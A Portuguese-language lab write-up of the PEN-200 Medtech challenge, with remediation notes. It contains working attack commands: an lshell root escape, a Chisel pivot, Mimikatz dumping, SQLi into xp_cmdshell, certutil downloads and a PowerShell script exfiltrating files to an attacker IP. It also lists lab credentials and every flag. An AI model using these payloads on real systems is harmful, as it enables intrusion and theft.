---
tags: [pentest, ctf, writeup, offsec, active-directory, sqli, pivot, chisel, bloodhound]
alvo: "192.168.131.120–122 / 172.16.131.10–14, 82–83"
hostname: "medtech.com"
plataforma: "OffSec PEN200"
servico: "SSH lshell, SQLi MSSQL, WinRM, AD, Chisel, BloodHound"
cve: ""
nivel: "Challenge Lab"
status: "rooted"
data: "2026-09-30"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Medtech (PEN200 Challenge Lab 1)

> **📁 Artefatos criados:**
> - `web02_full.py` — SQLi + certutil + PrintSpoofer64 + callback exfil
> - `get.ps1` — script PowerShell de exfiltração de proof.txt via HTTP callback
> - `mario_id_rsa` — chave SSH privada do usuário mario (extraída da VPN box)
> - `medtech_bh_*.zip` — dados BloodHound coletados via bloodhound-python

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Foothold: VPN Box (192.168.131.122)](#fase-2--foothold-vpn-box-192168131122)
- [Fase 3 — Pivô com Chisel](#fase-3--pivô-com-chisel)
- [Fase 4 — Mapeamento AD com BloodHound](#fase-4--mapeamento-ad-com-bloodhound)
- [Fase 5 — Comprometimento do AD (172.16.131.x)](#fase-5--comprometimento-do-ad-172161310x)
- [Fase 6 — WEB01 (192.168.131.120)](#fase-6--web01-192168131120)
- [Fase 7 — WEB02 (192.168.131.121) — SQLi + PrintSpoofer](#fase-7--web02-192168131121--sqli--printspoofer)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Flags — Resumo](#flags--resumo)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → SSH lshell offsec/password na VPN box (.122)
  → sudo openvpn GTFOBins → root + chave mario extraída
    → Chisel: server no Kali + client na VPN box → SOCKS5 reverso porta 1090
      → BloodHound (bloodhound-python via proxychains) → mapa completo do AD medtech.com
        → WinRM yoshi/Mushroom! em DEV04 → Mimikatz → leon/rabbit:) (Domain Admin direto)
          → WinRM leon em DC01, FILES02, PROD01, CLIENT01, CLIENT02
            → credentials.txt no DC01 → offsec/century62hisan51 → WEB01
              → WEB02: SQLi stacked queries → xp_cmdshell → certutil
                → PrintSpoofer64 → SYSTEM → proof.txt via HTTP callback
```

**Resumo executivo:** Lab corporativo médico com DMZ e rede interna AD. Vetor inicial: SSH lshell com escape via `sudo openvpn`. Pivô estabelecido com **Chisel** (tunnel reverso SOCKS5). AD mapeado com **BloodHound** — leon é membro direto de Domain Admins (1 hop). WEB02 exige SQLi + SeImpersonatePrivilege (PrintSpoofer64) por estar isolado do DC para autenticação de domínio.

---

## Como pensar neste alvo

- **Observação inicial:** DMZ com 3 hosts e rede interna 172.16.131.0/24. O .122 é dual-homed — gateway natural para pivô.
- **Restrição:** Rede interna não roteável; WEB02 isolado do DC (STATUS_NO_LOGON_SERVERS).
- **Pergunta ofensiva:** "Chisel funciona melhor que SSH -D para pivô?" → Sim — suporta reconexão automática e não requer SSH aberto após setup.
- **BloodHound revelou:** LEON é membro direto de Domain Admins. JOE pertence a Backup Operators (admincount=1). Nenhum usuário Kerberoastable ou AS-REP Roastable.
- **Caminho de ataque otimizado:** yoshi → DEV04 → Mimikatz → leon → tudo.

---

## Conceitos para iniciante total

### Chisel — Tunnel Reverso

- **O que é:** Ferramenta de tunneling TCP/UDP via WebSocket. O modo `--reverse` permite que o cliente (na máquina comprometida) se conecte ao servidor (no Kali) e abra um proxy SOCKS5 na máquina do atacante.
- **Por que usar em vez de SSH -D:** Funciona sem SSH server no host pivot, suporta reconexão automática, e o cliente pode ser transferido como único binário estático.
- **Como funciona aqui:**
  - Kali: `chisel server --port 8888 --reverse` — aguarda conexão
  - VPN box: `chisel client <KALI_IP>:8888 R:1090:socks` — conecta de volta e cria SOCKS5 na porta 1090 do Kali
- **Diferença do SSH -D:** No SSH, o tunnel é iniciado do Kali para o host pivot. No Chisel reverso, o **pivot inicia a conexão** — útil quando o pivot não tem SSH server acessível externamente.

### BloodHound — Mapeamento de AD

- **O que é:** Ferramenta de análise de Active Directory que modela as relações entre objetos (usuários, grupos, computadores, ACLs) como um grafo direcionado e encontra os caminhos mais curtos para comprometer domínios.
- **Por que funciona:** Consulta LDAP/SMB/RPC como usuário autenticado qualquer — não requer privilégios especiais para coletar.
- **Collector usado:** `bloodhound-python` (Python, roda do Kali via proxychains — sem precisar executar SharpHound.exe nos hosts Windows).
- **O que revelou no Medtech:** LEON → MemberOf → Domain Admins (1 hop direto). JOE em Backup Operators.

### lshell (Limited Shell)

- **O que é:** Shell restrito que permite apenas comandos pré-definidos (ls, cd, ping etc.).
- **Escape via sudo openvpn:** O `lshell` permite `sudo` se autorizado. O OpenVPN com `--script-security 2 --up /bin/sh` executa shell como root antes de qualquer restrição do lshell.

### SQLi — Stacked Queries (MSSQL)

- **O que é:** Injeção onde múltiplas queries são encadeadas com `;`. No MSSQL, permite executar stored procedures como `xp_cmdshell` além de apenas ler dados.
- **Por que o bug existe:** Entrada do usuário concatenada na query sem parametrização no `login.aspx` do WEB02.
- **Pipeline:** SQLi → `sp_configure xp_cmdshell=1` → `certutil` download → PrintSpoofer64 → SYSTEM → exfil.

### SeImpersonatePrivilege → PrintSpoofer64

- **O que é:** Privilégio que permite um processo se passar por outro token. Service accounts SQL recebem isso por design.
- **PrintSpoofer:** Força o serviço Print Spooler a autenticar via named pipe, captura o token SYSTEM e executa comando arbitrário.
- **Necessidade:** A conta `NT SERVICE\MSSQL$SQLEXPRESS` não tem acesso ao Desktop do Administrator — PrintSpoofer eleva para SYSTEM que tem.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do atacante (tun0) | `192.168.45.167` |
| VPN Box | `192.168.131.122` |
| WEB01 | `192.168.131.120` |
| WEB02 | `192.168.131.121` |
| Rede interna | `172.16.131.0/24` |
| DC01 | `172.16.131.10` |
| FILES02 | `172.16.131.11` |
| DEV04 | `172.16.131.12` |
| PROD01 | `172.16.131.13` |
| NTP (mario) | `172.16.131.14` |
| CLIENT01 | `172.16.131.82` |
| CLIENT02 | `172.16.131.83` |
| Ferramentas | `nmap, nxc (netexec), proxychains4, chisel, bloodhound-python, impacket, hashcat` |
| Ferramentas Windows | `PrintSpoofer64.exe` — `/root/Documentos/PENTEST_TOOLS/PRIVESC_WINDOWS/` |
| Wordlists | `rockyou.txt` |
| BloodHound CE | `bloodhound-start` (porta 8080, admin@example.com / Admin1234!) |

---

## Fase 1 — Reconhecimento

### Descoberta de hosts na DMZ

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.0/24
```

| Host | Portas abertas | Observação |
|---|---|---|
| 192.168.131.120 | 22, 80 | SSH + WEBrick Ruby |
| 192.168.131.121 | 80, 135, 445, 5985 | IIS + SMB + WinRM; signing:False |
| 192.168.131.122 | 22, 1194 | SSH (lshell) + OpenVPN → dual-homed |

```bash
nmap -p22,80,135,445,1194,5985 -sC -sV 192.168.131.120,121,122
```

---

## Fase 2 — Foothold: VPN Box (192.168.131.122)

### Acesso inicial — SSH com lshell

```bash
ssh offsec@192.168.131.122
# password
# lshell (shell restrito)
```

### Escalação — sudo openvpn (GTFOBins)

```bash
sudo openvpn --dev null --script-security 2 --up "/bin/sh -c sh"
# [sudo] password for offsec: password
# # (root shell)
```

**Por que funciona:** `--script-security 2` habilita execução de scripts externos; `--up` executa o script quando a interface VPN sobe — como processo filho do openvpn que roda como root.

### Flags

```bash
cat /home/offsec/local.txt   # 20d7a751875a4dcff7930ddf3918e204
cat /root/proof.txt          # ac6d428e896237fe171ce59a1ac1ca03
```

### Pós-exploração

```bash
# Extrair chave SSH do mario para NTP box
cat /home/mario/.ssh/id_rsa  # copiar para /tmp/mario_id_rsa no Kali (chmod 600)

# Adicionar chave pública do Kali para acesso root sem senha
echo "ssh-ed25519 AAAA..." >> /root/.ssh/authorized_keys
```

---

## Fase 3 — Pivô com Chisel

### Por que Chisel em vez de SSH -D

| Método | Vantagem | Limitação |
|---|---|---|
| SSH `-D 1080` | Nativo, sem binário extra | Requer SSH server ativo, sem reconexão automática |
| Chisel reverso | Cliente inicia conexão (firewall friendly), reconexão automática, binário único | Requer transferir binário para o pivot |

### Setup no Kali (servidor)

```bash
chisel server --port 8888 --reverse &
# 2026/09/30 server: Listening on http://0.0.0.0:8888
```

### Transferência e execução no pivot (VPN box)

```bash
# No Kali: servir o binário
cp /usr/bin/chisel /tmp/chisel_linux
cd /tmp && python3 -m http.server 8000 &

# Na VPN box (via SSH):
curl -s http://192.168.45.167:8000/chisel_linux -o /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel client 192.168.45.167:8888 R:1090:socks > /tmp/chisel_client.log 2>&1 &
# 2026/10/01 client: Connected (Latency 145ms)
```

**`R:1090:socks`** — o `R:` indica tunnel reverso; a VPN box abre SOCKS5 na porta 1090 **do servidor Kali**.

### Verificação no Kali

```bash
ss -tlnp | grep 1090
# LISTEN 0 4096 127.0.0.1:1090 (chisel)
```

### Configuração do proxychains

```bash
# /tmp/proxychains_chisel.conf
cat > /tmp/proxychains_chisel.conf << 'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5  127.0.0.1 1090
EOF

# Teste
proxychains4 -q -f /tmp/proxychains_chisel.conf nxc smb 172.16.131.10
# DC01 Windows Server 2022 Build 20348
```

---

## Fase 4 — Mapeamento AD com BloodHound

### Coleta com bloodhound-python (sem SharpHound)

```bash
mkdir -p /tmp/bh_medtech && cd /tmp/bh_medtech

proxychains4 -q -f /tmp/proxychains_chisel.conf \
  bloodhound-python \
    -d medtech.com \
    -u leon \
    -p 'rabbit:)' \
    -dc DC01.medtech.com \
    -ns 172.16.131.10 \
    --dns-tcp \
    -c All \
    --zip \
    -op medtech_bh \
    --disable-autogc
```

**`--dns-tcp`** — obrigatório via SOCKS5 (proxychains não suporta DNS UDP; TCP funciona).
**`-dc DC01.medtech.com`** — FQDN em vez de IP (impacket exige hostname para LDAP).

**Saída:**

```
INFO: Found 1 domains
INFO: Found 7 computers
INFO: Found 11 users
INFO: Found 52 groups
INFO: Found 2 gpos
INFO: Compressing output into medtech_bh_20260930_bloodhound.zip
```

### Iniciar BloodHound CE

```bash
# Pré-requisito: alterar senha do Neo4j
# http://localhost:7474 → ALTER CURRENT USER SET PASSWORD FROM 'neo4j' TO 'bloodhound'
# Atualizar /etc/bhapi/bhapi.json com "secret": "bloodhound"

cd /usr/lib/bloodhound && ./bin/bhapi -configfile /etc/bhapi/bhapi.json &
# BloodHound CE → http://localhost:8080
# Login: admin@example.com / Admin1234!
```

### Upload dos dados via API

```bash
JWT="<bearer token do localStorage após login>"

# Iniciar job
JOB_ID=$(curl -s -X POST -H "Authorization: Bearer $JWT" \
  http://localhost:8080/api/v2/file-upload/start | python3 -c "import sys,json; print(json.load(sys.stdin)['data']['id'])")

# Upload individual de cada JSON
for f in /tmp/bh_medtech/json/*.json; do
  curl -s -X POST -H "Authorization: Bearer $JWT" \
    -H "Content-Type: application/json" --data-binary "@$f" \
    "http://localhost:8080/api/v2/file-upload/$JOB_ID"
done

# Finalizar
curl -s -X PUT -H "Authorization: Bearer $JWT" \
  "http://localhost:8080/api/v2/file-upload/$JOB_ID/end"
```

> **Nota:** O BloodHound CE aceita cada JSON individualmente via `Content-Type: application/json` — o ZIP direto não é processado como esperado.

### Findings do BloodHound — medtech.com

| Finding | Detalhe |
|---|---|
| **Domain Admins** | `LEON@MEDTECH.COM` (membro direto — 1 hop), `ADMINISTRATOR@MEDTECH.COM` |
| **Caminho mais curto DA** | `yoshi → DEV04 (WinRM) → Mimikatz → leon → DA` |
| **Backup Operators** | `JOE@MEDTECH.COM` — admincount=1 por herança do AdminSDHolder |
| **Kerberoastable** | Nenhum (sem SPNs nos usuários de serviço) |
| **AS-REP Roastable** | Nenhum |
| **Computadores** | 7 objetos: DC01, FILES02, DEV04, PROD01, CLIENT01, CLIENT02, WEB02 |
| **WEB02** | Subdomínio `dmz.medtech.com` — isolado do DC para autenticação |

### Queries úteis (Neo4j Cypher)

```cypher
-- Todos os Domain Admins
MATCH (u:User)-[:MemberOf*1..]->(g:Group {name:"DOMAIN ADMINS@MEDTECH.COM"})
RETURN u.name

-- Caminho mais curto para DA
MATCH p=shortestPath((u:User)-[*1..10]->(g:Group {name:"DOMAIN ADMINS@MEDTECH.COM"}))
WHERE u.name <> "ADMINISTRATOR@MEDTECH.COM"
RETURN u.name, length(p), [r in relationships(p) | type(r)]

-- Usuários com Kerberoast potencial
MATCH (u:User) WHERE u.hasspn=true RETURN u.name

-- AdminCount=1 (herdado do AdminSDHolder)
MATCH (u:User) WHERE u.admincount=true RETURN u.name
```

---

## Fase 5 — Comprometimento do AD (172.16.131.x)

### FILES02 (172.16.131.11) — Credencial inicial + hash de wario

```bash
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.11 -u 'joe' -p 'Flowers1'
# [+] medtech.com\joe:Flowers1 (Pwn3d!)

proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.11 -u 'joe' -p 'Flowers1' \
  -X 'type C:\Users\joe\Documents\fileMonitorBackup.log'
# wario:fdf36048c1cf88f5603381c5e38feb8e

hashcat -m 1000 fdf36048c1cf88f5603381c5e38feb8e /usr/share/wordlists/rockyou.txt
# fdf36048c1cf88f5603381c5e38feb8e:Mushroom!
```

**Flags:** `7a213146dc7df12978aea6a6273049c4` (local) / `693bc095293c40063b0847275322ad4b` (proof)

### DEV04 (172.16.131.12) — Mimikatz → Domain Admin

```bash
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.12 -u 'yoshi' -p 'Mushroom!'
# [+] medtech.com\yoshi:Mushroom! (Pwn3d!)

# Mimikatz via WinRM
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.12 -u 'yoshi' -p 'Mushroom!' \
  -X 'C:\Tools\mimikatz.exe "sekurlsa::logonPasswords" "exit"'
# leon : rabbit:)  ← Domain Admin
```

**Credencial obtida: `leon / rabbit:)` (Domain Admin)**

**Flags:** `3abb26a2f6c43d24a4ed666ef83b27be` (local) / `2a8740298beda222454fc7df86c70dd4` (proof)

### DC01 (172.16.131.10)

```bash
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.10 -u 'leon' -p 'rabbit:)' \
  -X 'type C:\Users\Administrator\Desktop\proof.txt'
# 371810a2c1a7857fa85a709a9cfaa6fe

# Credencial extra encontrada no DC:
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.10 -u 'leon' -p 'rabbit:)' \
  -X 'type C:\Users\Administrator\Desktop\credentials.txt'
# web01: offsec/century62hisan51
```

### PROD01, CLIENT01, CLIENT02

```bash
# PROD01
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.13 -u 'leon' -p 'rabbit:)' \
  -X 'type C:\Users\Administrator\Desktop\proof.txt'
# 803097553ec3cb05d8ac78adab20fa12

# CLIENT01
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.82 -u 'leon' -p 'rabbit:)' \
  -X 'type C:\Users\Administrator\Desktop\proof.txt'
# d86f34b325da93d55b59dd4f68f78bce

# CLIENT02
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  nxc winrm 172.16.131.83 -u 'leon' -p 'rabbit:)' \
  -X 'type C:\Users\Public\local.txt && type C:\Users\Administrator\Desktop\proof.txt'
# 8ce4182b8adc2379af4ec0ec0b26f496 / 3d2017b22743ee731e8ecb6941ea35a1
```

### NTP / mario (172.16.131.14)

```bash
proxychains4 -q -f /tmp/proxychains_chisel.conf \
  ssh -o StrictHostKeyChecking=no -i /tmp/mario_id_rsa mario@172.16.131.14
cat /home/mario/local.txt
# c69a8d7f8c2094d041fe5684df54b922
```

---

## Fase 6 — WEB01 (192.168.131.120)

```bash
sshpass -p 'century62hisan51' ssh offsec@192.168.131.120
sudo -l  # (ALL) NOPASSWD: ALL
sudo cat /root/proof.txt
# b57470b5bc0906a97dad9325c27b0a39
```

---

## Fase 7 — WEB02 (192.168.131.121) — SQLi + PrintSpoofer

### Por que não funcionam credenciais de domínio no WEB02

O WEB02 está no subdomínio `dmz.medtech.com` e não tem linha de visão ao DC:

```bash
nxc winrm 192.168.131.121 -u 'leon' -p 'rabbit:)'
# [-] STATUS_NO_LOGON_SERVERS
impacket-psexec 'medtech.com/Administrator@192.168.131.121' -hashes '...:c33b5cf9...'
# [-] STATUS_LOGON_FAILURE
```

O único vetor de acesso é via a aplicação web.

### Reconhecimento do vetor SQLi

```bash
curl -s http://192.168.131.121/login.aspx | grep -i "input.*name"
# ctl00$ContentPlaceHolder1$UsernameTextBox  ← campo vulnerável
```

Inserir `'` no campo de usuário → erro SQL MSSQL visível → stacked queries confirmadas.

### Função base Python para SQLi (tokens VIEWSTATE dinâmicos)

```python
import requests, re

URL = "http://192.168.131.121/login.aspx"

def sqli(payload, timeout=35):
    s = requests.Session()           # nova sessão a cada chamada
    r = s.get(URL, timeout=10)
    vs  = re.search(r'__VIEWSTATE" value="([^"]+)"', r.text).group(1)
    vsg = re.search(r'__VIEWSTATEGENERATOR" value="([^"]+)"', r.text).group(1)
    ev  = re.search(r'__EVENTVALIDATION" value="([^"]+)"', r.text).group(1)
    data = {
        '__VIEWSTATE': vs, '__VIEWSTATEGENERATOR': vsg, '__EVENTVALIDATION': ev,
        'ctl00$ContentPlaceHolder1$UsernameTextBox': payload,
        'ctl00$ContentPlaceHolder1$PasswordTextBox': 'x',
        'ctl00$ContentPlaceHolder1$LoginButton': 'Login'
    }
    return s.post(URL, data=data, timeout=timeout)
```

> **Armadilha:** os tokens VIEWSTATE expiram. Criar uma nova `requests.Session()` dentro de cada chamada resolve o `AttributeError: NoneType has no attribute 'group'`.

### Passo 1 — Habilitar xp_cmdshell

```python
sqli("'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; --")
sqli("'; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; --")
```

### Passo 2 — Verificar contexto (whoami)

```python
sqli(f"'; EXEC xp_cmdshell 'powershell -c \"iwr http://192.168.45.167:8878/$(whoami) -UseBasicParsing\"'; --")
# Callback: /nt%20service/mssql$sqlexpress  ← sem acesso ao Desktop do admin
```

### Passo 3 — Preparar exfil script e PrintSpoofer no Kali

```bash
# Script de exfiltração: get.ps1
cat > /tmp/get.ps1 << 'EOF'
$f=(gc C:\Users\Administrator\Desktop\proof.txt -ea 0)
$e=[uri]::EscapeDataString($f)
iwr "http://192.168.45.167:8878/$e" -UseBasicParsing -TimeoutSec 5
EOF

# Servir arquivos
cp /root/Documentos/PENTEST_TOOLS/PRIVESC_WINDOWS/PrintSpoofer64.exe /tmp/ps64.exe
cd /tmp && python3 -m http.server 8000 &

# Listener de callback
python3 -c "
import http.server, threading
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self): print(self.path); self.send_response(200); self.end_headers()
    def log_message(self, *a): pass
http.server.HTTPServer(('0.0.0.0', 8878), H).serve_forever()
" &
```

### Passo 4 — Download no alvo e execução

```python
# Download de ps64.exe e get.ps1
sqli(f"'; EXEC xp_cmdshell 'certutil -urlcache -split -f http://192.168.45.167:8000/ps64.exe C:\\Windows\\Temp\\ps64.exe'; --")
sqli(f"'; EXEC xp_cmdshell 'certutil -urlcache -split -f http://192.168.45.167:8000/get.ps1 C:\\Windows\\Temp\\get.ps1'; --")

# PrintSpoofer → SYSTEM → executar get.ps1
sqli(f"'; EXEC xp_cmdshell 'C:\\Windows\\Temp\\ps64.exe -c \"powershell -ep bypass -f C:\\Windows\\Temp\\get.ps1\"'; --")
```

> **Lição aprendida:** Tentar escapar o PowerShell inline dentro do xp_cmdshell cria "escape hell" de aspas. A solução é usar um **script `.ps1` externo** baixado via certutil e executado com `-f`.

### Callback recebido

```
GET /1818215e34c9123fd6cae52215bcf9ea HTTP/1.1
```

**proof.txt WEB02: `1818215e34c9123fd6cae52215bcf9ea`**

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Chisel: `server cannot listen on R:127.0.0.1:1080` | Porta 1080 já usada pelo SSH -D | Usar porta 1090: `R:1090:socks` |
| `bloodhound-python` DNS timeout | Proxychains não suporta DNS UDP | Adicionar `--dns-tcp` |
| `bloodhound-python` erro FQDN | impacket rejeita IP como DC | Usar `-dc DC01.medtech.com` em vez de IP |
| BloodHound CE login falha com `admin/admin` | Senha gerada aleatoriamente na instalação inicial | Reset via PostgreSQL: gerar hash argon2id com `base64.b64encode` (com padding) |
| Upload ZIP para BloodHound CE retorna `total_files:0` | API não processa ZIP diretamente nessa versão | Upload de cada JSON individualmente com `Content-Type: application/json` |
| lshell bloqueia `&&` e pipes | Sintaxe avançada bloqueada | Usar `expect` script ou `sudo openvpn` direto |
| SQLi `AttributeError: NoneType.group` | Tokens VIEWSTATE expiraram | Nova `requests.Session()` por chamada |
| xp_cmdshell não lê proof.txt | `NT SERVICE\MSSQL$SQLEXPRESS` sem acesso ao Desktop do admin | PrintSpoofer64 para escalar para SYSTEM |
| PrintSpoofer não executa com payload inline | Escape hell: Python → xp_cmdshell → cmd → PowerShell | Script `.ps1` externo baixado via certutil |
| WinRM falha no WEB02 com credenciais de domínio | WEB02 isolado do DC — STATUS_NO_LOGON_SERVERS | SQLi é o único vetor |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| lshell escape via `sudo openvpn` | sudoers permite `openvpn` sem restrição de argumentos | Remover `openvpn` do sudoers ou usar `NOEXEC` |
| SQLi no login.aspx | Entrada concatenada na query sem parametrização | `SqlParameter` / prepared statements |
| `xp_cmdshell` habilitável | `sp_configure` acessível para a conta de serviço SQL | Revogar `ALTER SETTINGS` da conta de serviço |
| SeImpersonatePrivilege → SYSTEM | Service account SQL com privilégio excessivo | Usar Virtual Service Account sem SeImpersonate |
| Credencial `Mushroom!` reutilizada | Mesma senha para wario e yoshi | Password policy + auditoria de reutilização |
| Mimikatz dumpa leon em texto claro | WDigest credential caching ativo | `WDigest\UseLogonCredential = 0` + Protected Users |
| LEON membro direto de Domain Admins | Excesso de permissão — deveria ser grupo aninhado com just-in-time | Tiered model: remover LEON de Domain Admins, usar PAM/PIM |

---

## Glossário

- **lshell** — Limited Shell; shell restrito a comandos pré-definidos.
- **Chisel** — ferramenta de tunneling TCP via WebSocket; modo `--reverse` cria SOCKS5 no servidor a partir do cliente.
- **SOCKS5** — protocolo de proxy que tunela conexões TCP arbitrárias; configurado no `/etc/proxychains4.conf`.
- **proxychains** — força qualquer processo Linux a usar proxy SOCKS5/HTTP.
- **BloodHound CE** — Community Edition do BloodHound; analisa o AD como grafo e mapeia caminhos de ataque.
- **bloodhound-python** — collector Python que consulta LDAP/SMB do AD remotamente, sem necessidade de SharpHound.exe nos hosts.
- **Neo4j** — banco de dados de grafos usado pelo BloodHound CE.
- **Cypher** — linguagem de query do Neo4j (análoga ao SQL para grafos).
- **WinRM** — Windows Remote Management; administração remota Windows (porta 5985).
- **nxc / netexec** — cliente moderno para SMB/WinRM/LDAP em auditorias AD.
- **xp_cmdshell** — stored procedure MSSQL que executa comandos do SO.
- **SeImpersonatePrivilege** — permite impersonar tokens de outros usuários; abusado via PrintSpoofer/GodPotato.
- **PrintSpoofer64** — abusa do Print Spooler para capturar token SYSTEM via named pipe.
- **stacked queries** — SQLi que encadeia múltiplas queries com `;`.
- **VIEWSTATE** — campo oculto ASP.NET com estado serializado e assinado; precisa ser extraído dinamicamente.
- **certutil** — utilitário Windows para certificados; abusado para download de arquivos via `-urlcache`.
- **PTH (Pass-the-Hash)** — autenticação com hash NTLM sem a senha original.
- **Mimikatz** — ferramenta de extração de credenciais da memória Windows (LSASS).
- **DCSync** — simula um DC para extrair hashes de todos os usuários via `impacket-secretsdump`.
- **AdminSDHolder** — mecanismo AD que propaga ACLs a objetos privilegiados; causa `admincount=1`.
- **Backup Operators** — grupo AD que pode fazer backup de qualquer arquivo, incluindo SAM/NTDS.
- **dual-homed** — host com duas interfaces em redes distintas; gateway de pivô.
- **GTFOBins** — catálogo de binários Unix abusáveis (https://gtfobins.github.io).

---

## Flags — Resumo

| # | Host | IP | Flag | Valor |
|---|---|---|---|---|
| 1 | VPN (Linux) | 192.168.131.122 | local.txt | `20d7a751875a4dcff7930ddf3918e204` |
| 2 | VPN (Linux) | 192.168.131.122 | proof.txt | `ac6d428e896237fe171ce59a1ac1ca03` |
| 3 | WEB01 (Linux) | 192.168.131.120 | proof.txt | `b57470b5bc0906a97dad9325c27b0a39` |
| 4 | DC01 | 172.16.131.10 | proof.txt | `371810a2c1a7857fa85a709a9cfaa6fe` |
| 5 | FILES02 | 172.16.131.11 | local.txt | `7a213146dc7df12978aea6a6273049c4` |
| 6 | FILES02 | 172.16.131.11 | proof.txt | `693bc095293c40063b0847275322ad4b` |
| 7 | DEV04 | 172.16.131.12 | local.txt | `3abb26a2f6c43d24a4ed666ef83b27be` |
| 8 | DEV04 | 172.16.131.12 | proof.txt | `2a8740298beda222454fc7df86c70dd4` |
| 9 | PROD01 | 172.16.131.13 | proof.txt | `803097553ec3cb05d8ac78adab20fa12` |
| 10 | NTP (mario) | 172.16.131.14 | local.txt | `c69a8d7f8c2094d041fe5684df54b922` |
| 11 | CLIENT01 | 172.16.131.82 | proof.txt | `d86f34b325da93d55b59dd4f68f78bce` |
| 12 | CLIENT02 | 172.16.131.83 | local.txt | `8ce4182b8adc2379af4ec0ec0b26f496` |
| 13 | CLIENT02 | 172.16.131.83 | proof.txt | `3d2017b22743ee731e8ecb6941ea35a1` |
| 14 | WEB02 (Windows) | 192.168.131.121 | proof.txt | `1818215e34c9123fd6cae52215bcf9ea` |

**Total: 14/14 flags** ✓

---

## Cadeia de exploração resumida

```
nmap DMZ → SSH lshell offsec/password (.122)
  → sudo openvpn --script-security 2 --up "/bin/sh -c sh" → root
    → extrair mario_id_rsa + adicionar chave Kali em root/.ssh/authorized_keys
      → [CHISEL] server --port 8888 --reverse (Kali)
      → [CHISEL] client KALI:8888 R:1090:socks (VPN box) → SOCKS5 porta 1090
        → [BLOODHOUND] bloodhound-python --dns-tcp -dc DC01.medtech.com → mapa AD
          → Finding: LEON = Domain Admin (1 hop MemberOf)
            → proxychains nxc winrm .11 joe/Flowers1 → fileMonitorBackup.log → wario:Mushroom! → hashcat
              → proxychains nxc winrm .12 yoshi/Mushroom! → Mimikatz → leon/rabbit:) (Domain Admin)
                → proxychains nxc winrm [DC01, FILES02, DEV04, PROD01, CLIENT01, CLIENT02] leon/rabbit:)
                  → DC01 credentials.txt → offsec/century62hisan51 → ssh WEB01 → sudo cat proof.txt
                    → proxychains ssh mario_id_rsa mario@172.16.131.14 → local.txt
                      → WEB02: SQLi stacked queries → sp_configure xp_cmdshell=1
                        → certutil baixa ps64.exe + get.ps1 de Kali:8000
                          → ps64.exe -c "powershell -ep bypass -f get.ps1" → SYSTEM
                            → HTTP callback → proof.txt = 1818215e34c9123fd6cae52215bcf9ea
```
